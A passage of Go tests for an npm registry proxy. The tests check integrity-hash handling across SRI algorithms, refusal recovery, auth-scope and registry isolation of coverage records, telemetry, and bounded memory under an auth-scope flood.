					}},
				},
			},
			tarballSHA512: sha,
		}, versionMeta{version: "1.0.0", integrity: sri}, "anon", pkg+"-q.tgz", true, srv.nextRunAttemptSeq())
	}

	runtime.GC()
	runtime.GC()
	runtime.ReadMemStats(&after)
	runtime.KeepAlive(srv)

	var retained int64
	if after.HeapAlloc > before.HeapAlloc {
		retained = int64(after.HeapAlloc - before.HeapAlloc)
	}
	// If 2 MiB backing arrays were pinned, retained heap would be ~128 MiB+.
	const maxAllowedRetained = 24 << 20
	if retained > maxAllowedRetained {
		t.Fatalf("tracker retained %d MiB heap after GC (max %d MiB); backing strings may be pinned", retained>>20, maxAllowedRetained>>20)
	}
}

func TestRunSummaryRecoveryAcrossAllSupportedIntegrityAlgorithms(t *testing.T) {
	makeSRI := func(algo string, data []byte) string {
		switch algo {
		case "sha512":
			sum := sha512.Sum512(data)
			return "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
		case "sha384":
			sum := sha512.Sum384(data)
			return "sha384-" + base64.StdEncoding.EncodeToString(sum[:])
		case "sha256":
			sum := sha256.Sum256(data)
			return "sha256-" + base64.StdEncoding.EncodeToString(sum[:])
		case "sha1":
			sum := sha1.Sum(data)
			return "sha1-" + base64.StdEncoding.EncodeToString(sum[:])
		default:
			t.Fatalf("unsupported algo %s", algo)
			return ""
		}
	}

	cases := []struct {
		name      string
		buildDist func(tgz []byte) (integrity, shasum string)
	}{
		{
			name: "sri_sha512",
			buildDist: func(tgz []byte) (string, string) {
				return makeSRI("sha512", tgz), ""
			},
		},
		{
			name: "sri_sha384",
			buildDist: func(tgz []byte) (string, string) {
				return makeSRI("sha384", tgz), ""
			},
		},
		{
			name: "sri_sha256",
			buildDist: func(tgz []byte) (string, string) {
				return makeSRI("sha256", tgz), ""
			},
		},
		{
			name: "sri_sha1",
			buildDist: func(tgz []byte) (string, string) {
				return makeSRI("sha1", tgz), ""
			},
		},
		{
			name: "sri_multi_sha1_sha256",
			buildDist: func(tgz []byte) (string, string) {
				return makeSRI("sha1", tgz) + " " + makeSRI("sha256", tgz), ""
			},
		},
		{
			name: "legacy_shasum_only",
			buildDist: func(tgz []byte) (string, string) {
				sum := sha1.Sum(tgz)
				return "", hex.EncodeToString(sum[:])
			},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			pkg := "sri-pkg-" + strings.ReplaceAll(tc.name, "_", "-")
			tgz1 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "exports.v = 1;\n"})
			tgz2 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "exports.v = 2;\n"})
			integrity1, shasum1 := tc.buildDist(tgz1)
			integrity2, shasum2 := tc.buildDist(tgz2)

			var attempts atomic.Int32
			var upstream *httptest.Server
			upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				switch r.URL.Path {
				case "/" + pkg:
					dist := map[string]string{"tarball": fmt.Sprintf("%s/%s/-/%s-1.0.0.tgz", upstream.URL, pkg, pkg)}
					if integrity1 != "" {
						dist["integrity"] = integrity1
					}
					if shasum1 != "" {
						dist["shasum"] = shasum1
					}
					doc := map[string]any{
						"name":      pkg,
						"dist-tags": map[string]string{"latest": "1.0.0"},
						"time":      map[string]string{"1.0.0": "2020-01-01T00:00:00Z"},
						"versions": map[string]any{
							"1.0.0": map[string]any{
								"name":    pkg,
								"version": "1.0.0",
								"dist":    dist,
							},
						},
					}
					w.Header().Set("Content-Type", "application/json")
					_ = json.NewEncoder(w).Encode(doc)
				case "/" + pkg + "/-/" + pkg + "-1.0.0.tgz":
					if attempts.Add(1) == 1 {
						http.Error(w, "transient 502", http.StatusBadGateway)
						return
					}
					_, _ = w.Write(tgz1)
				default:
					http.NotFound(w, r)
				}
			}))
			defer upstream.Close()

			st, err := store.New(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			srv, err := NewServer(Config{
				UpstreamURL:          upstream.URL,
				Store:                st,
				Engine:               policy.NewEngine(policy.DefaultOptions()),
				FailMode:             FailClosed,
				AllowPrivateUpstream: true,
				TrackRunSummary:      true,
			})
			if err != nil {
				t.Fatal(err)
			}

			// 1. Initial GET fails with 502 -> unresolved refusal recorded under tc's integrity format.
			w1 := httptest.NewRecorder()
			srv.ServeHTTP(w1, httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/"+pkg+"/-/"+pkg+"-1.0.0.tgz", nil))
			if w1.Code != http.StatusBadGateway {
				t.Fatalf("attempt 1: got %d, want 502", w1.Code)
			}
			if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 {
				t.Fatalf("attempt 1: expected 1 unresolved refusal, got %+v", sum)
			}

			// 2. Delivering a DIFFERENT digest under the same integrity algorithm must NOT clear refusal 1.
			sha2 := store.SHA512Hex(tgz2)
			srv.recordRunEvent(tarballEvalResult{
				decision: model.PolicyDecision{
					Decision: model.DecisionAllowFastLane,
					Delta: model.DeltaReport{
						Package:    pkg,
						NewVersion: "1.0.0",
						NewSHA512:  sha2,
					},
				},
				tarballSHA512: sha2,
			}, versionMeta{version: "1.0.0", integrity: integrity2, shasum: shasum2}, "anon", pkg+"-1.0.0.tgz", true, srv.nextRunAttemptSeq())
			if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 || sum.RecoveredRefusals != 0 {
				t.Fatalf("different digest cleared refusal for %s: %+v", tc.name, sum)
			}

			// 3. Retry GET for the exact matching artifact succeeds and clears refusal 1.
			w2 := httptest.NewRecorder()
			srv.ServeHTTP(w2, httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/"+pkg+"/-/"+pkg+"-1.0.0.tgz", nil))
			if w2.Code != http.StatusOK {
				t.Fatalf("attempt 2: got %d, want 200", w2.Code)
			}
			sum := srv.RunSummary()
			if sum.HasUnresolvedRefusals() || sum.RecoveredRefusals != 1 {
				t.Fatalf("matching retry failed to clear refusal for %s: %+v", tc.name, sum)
			}
		})
	}
}

func TestRunSummaryPackumentDeliveryStrictnessAndAuthScope(t *testing.T) {
	tgz := buildTestTarball(t, "auth-meta-pkg", "1.0.0", nil, map[string]string{"index.js": "exports.ok = 1;\n"})
	sri := sriSHA512(tgz)

	var metaFail atomic.Bool
	var tarFail atomic.Bool
	metaFail.Store(true)

	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/auth-meta-pkg":
			if metaFail.Load() {
				http.Error(w, "upstream metadata 503", http.StatusServiceUnavailable)
				return
			}
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprintf(w, `{"name":"auth-meta-pkg","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2020-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"auth-meta-pkg","version":"1.0.0","dist":{"tarball":"%s/auth-meta-pkg/-/auth-meta-pkg-1.0.0.tgz","integrity":"%s"}}}}`,
				upstream.URL, sri)
		case "/auth-meta-pkg/-/auth-meta-pkg-1.0.0.tgz":
			if tarFail.Load() {
				http.Error(w, "upstream tarball 502", http.StatusBadGateway)
				return
			}
			_, _ = w.Write(tgz)
		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          upstream.URL,
		Store:                st,
		Engine:               policy.NewEngine(policy.DefaultOptions()),
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
		TrackRunSummary:      true,
	})
	if err != nil {
		t.Fatal(err)
	}

	doReq := func(method, path, auth string, rw http.ResponseWriter) {
		req := httptest.NewRequest(method, "http://127.0.0.1:4873"+path, nil)
		if auth != "" {
			req.Header.Set("Authorization", auth)
		}
		srv.ServeHTTP(rw, req)
	}

	// 1. Packument GET fails for anon -> unresolved refusal.
	w := httptest.NewRecorder()
	doReq(http.MethodGet, "/auth-meta-pkg", "", w)
	if w.Code != http.StatusBadGateway {
		t.Fatalf("packument fail: got %d, want 502", w.Code)
	}
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 {
		t.Fatalf("expected 1 packument refusal, got %+v", sum)
	}

	// Upstream recovers, but HEAD must NOT clear the GET packument refusal.
	metaFail.Store(false)
	w = httptest.NewRecorder()
	doReq(http.MethodHead, "/auth-meta-pkg", "", w)
	if w.Code != http.StatusOK {
		t.Fatalf("packument HEAD: got %d, want 200", w.Code)
	}
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 {
		t.Fatalf("packument HEAD must not clear GET refusal, got %+v", sum)
	}

	// Incomplete packument body write (cache MISS or HIT) must NOT clear the refusal.
	failW := &failingBodyWriter{failAfter: 10}
	doReq(http.MethodGet, "/auth-meta-pkg", "", failW)
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 || !strings.Contains(sum.Refusals[0].Message, "packument delivery incomplete") {
		t.Fatalf("incomplete packument delivery must stay unresolved, got %+v", sum)
	}

	// A different auth scope delivering the packument must NOT clear anon's refusal.
	w = httptest.NewRecorder()
	doReq(http.MethodGet, "/auth-meta-pkg", "Bearer token-A", w)
	if w.Code != http.StatusOK {
		t.Fatalf("auth packument GET: got %d, want 200", w.Code)
	}
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 {
		t.Fatalf("different auth scope must not clear anon packument refusal, got %+v", sum)
	}

	// Full GET for anon clears anon's packument refusal cleanly.
	w = httptest.NewRecorder()
	doReq(http.MethodGet, "/auth-meta-pkg", "", w)
	if w.Code != http.StatusOK {
		t.Fatalf("anon packument recovery: got %d, want 200", w.Code)
	}
	if sum := srv.RunSummary(); sum.HasUnresolvedRefusals() || sum.RecoveredRefusals != 1 {
		t.Fatalf("anon packument recovery failed: %+v", sum)
	}

	// 2. Tarball auth scope isolation: token-A refusal must not be cleared by token-B or anon.
	tarFail.Store(true)
	w = httptest.NewRecorder()
	doReq(http.MethodGet, "/auth-meta-pkg/-/auth-meta-pkg-1.0.0.tgz", "Bearer token-A", w)
	if w.Code != http.StatusBadGateway {
		t.Fatalf("token-A tarball fail: got %d, want 502", w.Code)
	}
	tarFail.Store(false)

	w = httptest.NewRecorder()
	doReq(http.MethodGet, "/auth-meta-pkg/-/auth-meta-pkg-1.0.0.tgz", "Bearer token-B", w)
	if w.Code != http.StatusOK {
		t.Fatalf("token-B tarball GET: got %d, want 200", w.Code)
	}
	if sum := srv.RunSummary(); sum.UnresolvedRefusals != 1 {
		t.Fatalf("token-B delivery must not clear token-A refusal, got %+v", sum)
	}

	w = httptest.NewRecorder()
	doReq(http.MethodGet, "/auth-meta-pkg/-/auth-meta-pkg-1.0.0.tgz", "Bearer token-A", w)
	if w.Code != http.StatusOK {
		t.Fatalf("token-A tarball recovery: got %d, want 200", w.Code)
	}
	if sum := srv.RunSummary(); sum.HasUnresolvedRefusals() || sum.RecoveredRefusals != 2 {
		t.Fatalf("token-A tarball recovery failed: %+v", sum)
	}
}

func TestRunSummaryCoverageAndTelemetry(t *testing.T) {
	tarBytes := buildTestTarball(t, "cov-demo", "1.0.0", nil, map[string]string{
		"index.js": "module.exports = () => 42;\n",
	})
	sri512 := sriSHA512(tarBytes)
	sha512Hex := parseSHA512FromSRI(sri512)
	sum256 := sha256.Sum256(tarBytes)
	sri256 := "sha256-" + base64.StdEncoding.EncodeToString(sum256[:])
	tamperedSRI := sriSHA512([]byte("tampered-payload"))
	tamperedSHA := parseSHA512FromSRI(tamperedSRI)

	var upstream *httptest.Server
	upstream = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/cov-demo":
			w.Header().Set("Content-Type", "application/json")
			if strings.Contains(strings.ToLower(r.Header.Get("Accept")), "install-v1") {
				fmt.Fprintf(w, `{"name":"cov-demo","dist-tags":{"latest":"1.0.0"},"versions":{"1.0.0":{"name":"cov-demo","version":"1.0.0","dist":{"tarball":"%s/cov-demo/-/cov-demo-1.0.0.tgz","integrity":%q}}}}`, upstream.URL, sri512)
				return
			}
			fmt.Fprintf(w, `{"name":"cov-demo","dist-tags":{"latest":"1.0.0"},"time":{"1.0.0":"2020-01-01T00:00:00Z"},"versions":{"1.0.0":{"name":"cov-demo","version":"1.0.0","dist":{"tarball":"%s/cov-demo/-/cov-demo-1.0.0.tgz","integrity":%q}}}}`, upstream.URL, sri512)
		case "/cov-demo/-/cov-demo-1.0.0.tgz":
			w.Header().Set("Content-Type", "application/octet-stream")
			_, _ = w.Write(tarBytes)
		default:
			http.NotFound(w, r)
		}
	}))
	defer upstream.Close()

	osvSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{}`))
	}))
	defer osvSrv.Close()

	dataDir := t.TempDir()
	newSrv := func() *Server {
		t.Helper()
		st, err := store.New(dataDir)
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          upstream.URL,
			Store:                st,
			OSVClient:            osv.NewClient(osv.Options{BaseURL: osvSrv.URL}),
			AllowPrivateUpstream: true,
			TrackRunSummary:      true,
		})
		if err != nil {
			t.Fatal(err)
		}
		return srv
	}

	// 1. Cold CAS run: freshly inspected under current policy.
	coldSrv := newSrv()
	req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/cov-demo", nil)
	req.Header.Set("Accept", "application/vnd.npm.install-v1+json")
	w := httptest.NewRecorder()
	coldSrv.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("cold packument status=%d body=%s", w.Code, w.Body.String())
	}

	req = httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/cov-demo/-/cov-demo-1.0.0.tgz", nil)
	w = httptest.NewRecorder()
	coldSrv.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("cold tarball status=%d body=%s", w.Code, w.Body.String())
	}

	coldSum := coldSrv.RunSummary()
	if coldSum.ObservedEvaluatedFresh != 1 || coldSum.ObservedEvaluatedWarmCAS != 0 || coldSum.ObservedPriorVerdictReused != 0 {
		t.Fatalf("unexpected cold coverage counts: %+v", coldSum)
	}
	regOrigin := coldSrv.UpstreamOrigin()
	if kind, ok := coldSrv.LookupObservedArtifact(regOrigin, "cov-demo", "1.0.0", sha512Hex, sri512); !ok || kind != CoverageEvaluatedFresh {
		t.Fatalf("expected CoverageEvaluatedFresh for exact registry+digest, got (%q, %v)", kind, ok)
	}
	// Registry binding: identical (pkg, version, digest) from a different registry origin or empty origin must NOT match!
	if kind, ok := coldSrv.LookupObservedArtifact("https://other.registry.example", "cov-demo", "1.0.0", sha512Hex, sri512); ok || kind != CoverageUnobserved {
		t.Fatalf("different registry origin must be unobserved, got (%q, %v)", kind, ok)
	}
	if kind, ok := coldSrv.LookupObservedArtifact("", "cov-demo", "1.0.0", sha512Hex, sri512); ok || kind != CoverageUnobserved {
		t.Fatalf("empty registry origin must be unobserved, got (%q, %v)", kind, ok)
	}
	// Digest binding: tampered digest or missing digest must NOT match!
	if kind, ok := coldSrv.LookupObservedArtifact(regOrigin, "cov-demo", "1.0.0", tamperedSHA, tamperedSRI); ok || kind != CoverageUnobserved {
		t.Fatalf("tampered digest must be unobserved, got (%q, %v)", kind, ok)
	}
	if kind, ok := coldSrv.LookupObservedArtifact(regOrigin, "cov-demo", "1.0.0", "", ""); ok || kind != CoverageUnobserved {
		t.Fatalf("missing digest must be unobserved, got (%q, %v)", kind, ok)
	}
	// Telemetry verification on cold run (abbreviated client packument + full security packument!).
	tel := coldSum.Telemetry
	if tel.PackumentRequests != 1 || tel.PackumentUpstreamFetches != 1 || tel.SecurityPackumentFetches != 1 {
		t.Fatalf("expected 1 client packument + 1 security packument fetch, got %+v", tel)
	}
	if tel.TarballRequests != 1 || tel.TarballUpstreamFetches != 1 || tel.TarballCacheHits != 0 {
		t.Fatalf("unexpected cold tarball telemetry: %+v", tel)
	}
	if tel.OSVTargetLookups != 1 || tel.OSVHTTPRequests != 1 || tel.TarballUpstreamBytes != int64(len(tarBytes)) || tel.TarballResponseBytes != int64(len(tarBytes)) {
		t.Fatalf("unexpected cold byte/OSV telemetry: %+v", tel)
	}

	// 2. Warm CAS run in a fresh server sharing dataDir: re-evaluated under current policy.
	warmSrv := newSrv()
	req = httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/cov-demo/-/cov-demo-1.0.0.tgz", nil)
	w = httptest.NewRecorder()
	warmSrv.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("warm tarball status=%d body=%s", w.Code, w.Body.String())
	}
	warmSum := warmSrv.RunSummary()
	if warmSum.ObservedEvaluatedFresh != 0 || warmSum.ObservedEvaluatedWarmCAS != 1 || warmSum.ObservedPriorVerdictReused != 0 {
		t.Fatalf("unexpected warm coverage counts: %+v", warmSum)
	}
	if kind, ok := warmSrv.LookupObservedArtifact(regOrigin, "cov-demo", "1.0.0", sha512Hex, sri512); !ok || kind != CoverageEvaluatedWarmCAS {
		t.Fatalf("expected CoverageEvaluatedWarmCAS, got (%q, %v)", kind, ok)
	}
	if warmSum.Telemetry.TarballCacheHits != 1 || warmSum.Telemetry.TarballUpstreamFetches != 0 || warmSum.Telemetry.OSVHTTPRequests != 1 {
		t.Fatalf("unexpected warm telemetry: %+v", warmSum.Telemetry)
	}

	// 3. Non-SHA-512 SRI lookup + fresh precedence over warm_cas (same registry & auth scope).
	warmSrv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta: model.DeltaReport{
				Package:    "cov-demo",
				NewVersion: "1.0.0",
				NewSHA512:  sha512Hex,
			},
		},
		tarballSHA512: sha512Hex,
		cacheHit:      false,
	}, versionMeta{version: "1.0.0", integrity: sri256}, "anon", "cov-demo-1.0.0.tgz", true, warmSrv.nextRunAttemptSeq())
	if kind, ok := warmSrv.LookupObservedArtifact(regOrigin, "cov-demo", "1.0.0", "", sri256); !ok || kind != CoverageEvaluatedFresh {
		t.Fatalf("expected CoverageEvaluatedFresh via non-SHA-512 SRI, got (%q, %v)", kind, ok)
	}
	// A subsequent warm hit must not downgrade CoverageEvaluatedFresh.
	warmSrv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta: model.DeltaReport{
				Package:    "cov-demo",
				NewVersion: "1.0.0",
				NewSHA512:  sha512Hex,
			},
		},
		tarballSHA512: sha512Hex,
		cacheHit:      true,
	}, versionMeta{version: "1.0.0", integrity: sri256}, "anon", "cov-demo-1.0.0.tgz", true, warmSrv.nextRunAttemptSeq())
	if kind, ok := warmSrv.LookupObservedArtifact(regOrigin, "cov-demo", "1.0.0", sha512Hex, sri512); !ok || kind != CoverageEvaluatedFresh {
		t.Fatalf("fresh evaluation must not downgrade to warm_cas, got (%q, %v)", kind, ok)
	}
}

func TestRunSummaryCoverageRegistryAndAuthContextIsolation(t *testing.T) {
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:     "https://registry.npmjs.org",
		Store:           st,
		FailMode:        FailClosed,
		TrackRunSummary: true,
	})
	if err != nil {
		t.Fatal(err)
	}

	tarBytes := buildTestTarball(t, "iso-pkg", "1.0.0", nil, map[string]string{"index.js": "exports.a = 1;\n"})
	sha512Hex := store.SHA512Hex(tarBytes)
	sri512 := sriSHA512(tarBytes)

	// 1. Identical (pkg, version, digest) across two different registry origins
	//    recorded in tracker must stay completely isolated.
	tkr := srv.runTracker
	tkr.mu.Lock()
	tkr.recordObservedCoverageLocked(artifactIdentity{
		registry:  "https://registry.npmjs.org",
		authScope: "anon",
		pkg:       "iso-pkg",
		version:   "1.0.0",
		integrity: sri512,
		sha512:    sha512Hex,
	}, model.DecisionAllowFastLane, false, true)
	tkr.recordObservedCoverageLocked(artifactIdentity{
		registry:  "https://private.corp.example",
		authScope: "anon",
		pkg:       "iso-pkg",
		version:   "1.0.0",
		integrity: sri512,
		sha512:    sha512Hex,
	}, model.DecisionAllowFastLane, true, true)
	tkr.mu.Unlock()

	sum := srv.RunSummary()
	if sum.ObservedEvaluatedFresh != 1 || sum.ObservedEvaluatedWarmCAS != 1 {
		t.Fatalf("expected 1 fresh (npmjs) + 1 warm (private) kept distinct, got %+v", sum)
	}
	if k, ok := srv.LookupObservedArtifact("https://registry.npmjs.org", "iso-pkg", "1.0.0", sha512Hex, sri512); !ok || k != CoverageEvaluatedFresh {
		t.Fatalf("npmjs lookup = (%q, %v), want fresh", k, ok)
	}
	if k, ok := srv.LookupObservedArtifact("https://private.corp.example", "iso-pkg", "1.0.0", sha512Hex, sri512); !ok || k != CoverageEvaluatedWarmCAS {
		t.Fatalf("private lookup = (%q, %v), want warm_cas", k, ok)
	}
	if k, ok := srv.LookupObservedArtifact("https://unseen.registry.example", "iso-pkg", "1.0.0", sha512Hex, sri512); ok || k != CoverageUnobserved {
		t.Fatalf("unseen registry must be unobserved, got (%q, %v)", k, ok)
	}

	// 2. Identical (registry, pkg, version, digest) across two distinct auth
	//    contexts: auth-scoped lookup isolates each context, while auth-unaware
	//    LookupObservedArtifact conservatively treats multi-auth provenance as ambiguous/unobserved.
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta:    model.DeltaReport{Package: "auth-pkg", NewVersion: "1.0.0", NewSHA512: sha512Hex},
		},
		tarballSHA512: sha512Hex,
		cacheHit:      false,
	}, versionMeta{version: "1.0.0", integrity: sri512}, "auth:tenant-a", "auth-pkg-1.0.0.tgz", true, srv.nextRunAttemptSeq())
	// Single auth scope: exact lookup succeeds; wrong auth scope fails.
	if k, ok := srv.LookupObservedArtifactInAuthScope("https://registry.npmjs.org", "auth:tenant-a", "auth-pkg", "1.0.0", sha512Hex, sri512); !ok || k != CoverageEvaluatedFresh {
		t.Fatalf("tenant-a auth-scoped lookup = (%q, %v), want fresh", k, ok)
	}
	if k, ok := srv.LookupObservedArtifactInAuthScope("https://registry.npmjs.org", "auth:tenant-b", "auth-pkg", "1.0.0", sha512Hex, sri512); ok || k != CoverageUnobserved {
		t.Fatalf("tenant-b must NOT match tenant-a observation, got (%q, %v)", k, ok)
	}
	// Second distinct auth context observes the same (registry, pkg, version, digest):
	// both auth scopes remain tracked distinctly, while auth-unaware reconciliation
	// refuses to guess and reports CoverageUnobserved.
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta:    model.DeltaReport{Package: "auth-pkg", NewVersion: "1.0.0", NewSHA512: sha512Hex},
		},
		tarballSHA512: sha512Hex,
		cacheHit:      true,
	}, versionMeta{version: "1.0.0", integrity: sri512}, "auth:tenant-b", "auth-pkg-1.0.0.tgz", true, srv.nextRunAttemptSeq())

	if k, ok := srv.LookupObservedArtifactInAuthScope("https://registry.npmjs.org", "auth:tenant-b", "auth-pkg", "1.0.0", sha512Hex, sri512); !ok || k != CoverageEvaluatedWarmCAS {
		t.Fatalf("tenant-b auth-scoped lookup = (%q, %v), want warm_cas", k, ok)
	}
	if k, ok := srv.LookupObservedArtifact("https://registry.npmjs.org", "auth-pkg", "1.0.0", sha512Hex, sri512); ok || k != CoverageUnobserved {
		t.Fatalf("multi-auth ambiguous provenance must be unobserved in auth-unaware lookup, got (%q, %v)", k, ok)
	}

	// 3. Quarantined under one auth scope and delivered under another:
	//    auth-unaware LookupObservedArtifact must conservatively report unobserved.
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionQuarantine,
			Reason:   "blocked under tenant-a",
			Delta:    model.DeltaReport{Package: "quar-pkg", NewVersion: "1.0.0", NewSHA512: sha512Hex},
		},
		tarballSHA512: sha512Hex,
	}, versionMeta{version: "1.0.0", integrity: sri512}, "auth:tenant-a", "quar-pkg-1.0.0.tgz", false, srv.nextRunAttemptSeq())
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta:    model.DeltaReport{Package: "quar-pkg", NewVersion: "1.0.0", NewSHA512: sha512Hex},
		},
		tarballSHA512: sha512Hex,
	}, versionMeta{version: "1.0.0", integrity: sri512}, "auth:tenant-b", "quar-pkg-1.0.0.tgz", true, srv.nextRunAttemptSeq())

	if k, ok := srv.LookupObservedArtifact("https://registry.npmjs.org", "quar-pkg", "1.0.0", sha512Hex, sri512); ok || k != CoverageUnobserved {
		t.Fatalf("artifact quarantined under another auth context must be unobserved, got (%q, %v)", k, ok)
	}
	if k, ok := srv.LookupObservedArtifactInAuthScope("https://registry.npmjs.org", "auth:tenant-a", "quar-pkg", "1.0.0", sha512Hex, sri512); ok || k != CoverageUnobserved {
		t.Fatalf("quarantined auth scope must be unobserved, got (%q, %v)", k, ok)
	}

	// 4. Primary SHA-512 quarantined after earlier alt-SRI delivery must NOT fall
	//    through to the alternate SRI token.
	sum256 := sha256.Sum256(tarBytes)
	sri256 := "sha256-" + base64.StdEncoding.EncodeToString(sum256[:])
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionAllowFastLane,
			Delta:    model.DeltaReport{Package: "alt-pkg", NewVersion: "1.0.0", NewSHA512: sha512Hex},
		},
		tarballSHA512: sha512Hex,
	}, versionMeta{version: "1.0.0", integrity: sri256}, "anon", "alt-pkg-1.0.0.tgz", true, srv.nextRunAttemptSeq())
	srv.recordRunEvent(tarballEvalResult{
		decision: model.PolicyDecision{
			Decision: model.DecisionQuarantine,
			Reason:   "quarantined later",
			Delta:    model.DeltaReport{Package: "alt-pkg", NewVersion: "1.0.0", NewSHA512: sha512Hex},
		},
		tarballSHA512: sha512Hex,
	}, versionMeta{version: "1.0.0"}, "anon", "alt-pkg-1.0.0.tgz", false, srv.nextRunAttemptSeq())
	if k, ok := srv.LookupObservedArtifact("https://registry.npmjs.org", "alt-pkg", "1.0.0", sha512Hex, sri256); ok || k != CoverageUnobserved {
		t.Fatalf("quarantined primary SHA-512 must not fall through to alt SRI, got (%q, %v)", k, ok)
	}
	if k, ok := srv.LookupObservedArtifactInAuthScope("https://registry.npmjs.org", "anon", "alt-pkg", "1.0.0", sha512Hex, sri256); ok || k != CoverageUnobserved {
		t.Fatalf("quarantined primary SHA-512 must not fall through in auth-scoped lookup, got (%q, %v)", k, ok)
	}
}

func TestRunSummaryCoverageAuthFloodAndSaturationConservative(t *testing.T) {
	newTestServer := func(t *testing.T) *Server {
		t.Helper()
		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:     "https://registry.npmjs.org",
			Store:           st,
			FailMode:        FailClosed,
			TrackRunSummary: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		return srv
	}

	tarBytes := buildTestTarball(t, "flood-pkg", "1.0.0", nil, map[string]string{"index.js": "exports.v = 1;\n"})
	sha512Hex := store.SHA512Hex(tarBytes)
	sri512 := sriSHA512(tarBytes)

	// 1. Adversarial auth-scope flood against a single quarantined artifact:
	//    thousands of distinct Authorization scopes must stay strictly bounded in
	//    memory, saturate to O(1) conservative state, never allow a single
	//    delivery to clear the quarantine, and report coverage conservatively.
	t.Run("single_artifact_auth_scope_flood_bounded", func(t *testing.T) {
		srv := newTestServer(t)
		const floodCount = 4096
		for i := range floodCount {
			scope := fmt.Sprintf("auth:flood-%05d", i)
			srv.recordRunEvent(tarballEvalResult{
				decision: model.PolicyDecision{
					Decision: model.DecisionQuarantine,
					Reason:   "adversarial quarantine flood",
					Delta:    model.DeltaReport{Package: "flood-pkg", NewVersion: "1.0.0", NewSHA512: sha512Hex},
				},
				tarballSHA512: sha512Hex,
			}, versionMeta{version: "1.0.0", integrity: sri512}, scope, "flood-pkg-1.0.0.tgz", false, srv.nextRunAttemptSeq())
		}

		// A later delivery under a fresh auth scope must NOT clear the saturated
		// quarantine state or report positive coverage.
		srv.recordRunEvent(tarballEvalResult{
			decision: model.PolicyDecision{
				Decision: model.DecisionAllowFastLane,
				Delta:    model.DeltaReport{Package: "flood-pkg", NewVersion: "1.0.0", NewSHA512: sha512Hex},
			},
			tarballSHA512: sha512Hex,
		}, versionMeta{version: "1.0.0", integrity: sri512}, "auth:clean-after-flood", "flood-pkg-1.0.0.tgz", true, srv.nextRunAttemptSeq())

		rk := coverageRegistryDigestKey("https://registry.npmjs.org", "flood-pkg", "1.0.0", "sha512:"+sha512Hex)
		tkr := srv.runTracker
		tkr.mu.Lock()
		qst := tkr.observedQuarantinedAuth[rk]
		retainedScopes := tkr.observedQuarantinedAuthScopes
		perKeyScopes := len(qst.scopes)
		saturated := qst.saturated
		truncated := tkr.coverageTruncated
		tkr.mu.Unlock()

		if !saturated || !truncated {
			t.Fatalf("expected saturated quarantine state and truncated flag after %d scopes, got saturated=%v truncated=%v", floodCount, saturated, truncated)
		}
		if perKeyScopes != 0 || retainedScopes != 0 {
			t.Fatalf("expected O(1) memory with 0 retained inner scopes after saturation, got perKey=%d total=%d", perKeyScopes, retainedScopes)
		}
		if sum := srv.RunSummary(); !sum.CoverageTrackingTruncated {
			t.Fatalf("expected RunSummary.CoverageTrackingTruncated=true, got %+v", sum)
		}
		if k, ok := srv.LookupObservedArtifact("https://registry.npmjs.org", "flood-pkg", "1.0.0", sha512Hex, sri512); ok || k != CoverageUnobserved {
			t.Fatalf("saturated flood artifact must report CoverageUnobserved, got (%q, %v)", k, ok)
		}
		if k, ok := srv.LookupObservedArtifactInAuthScope("https://registry.npmjs.org", "auth:clean-after-flood", "flood-pkg", "1.0.0", sha512Hex, sri512); ok || k != CoverageUnobserved {
			t.Fatalf("truncated tracker must report CoverageUnobserved even for auth-scoped lookup, got (%q, %v)", k, ok)
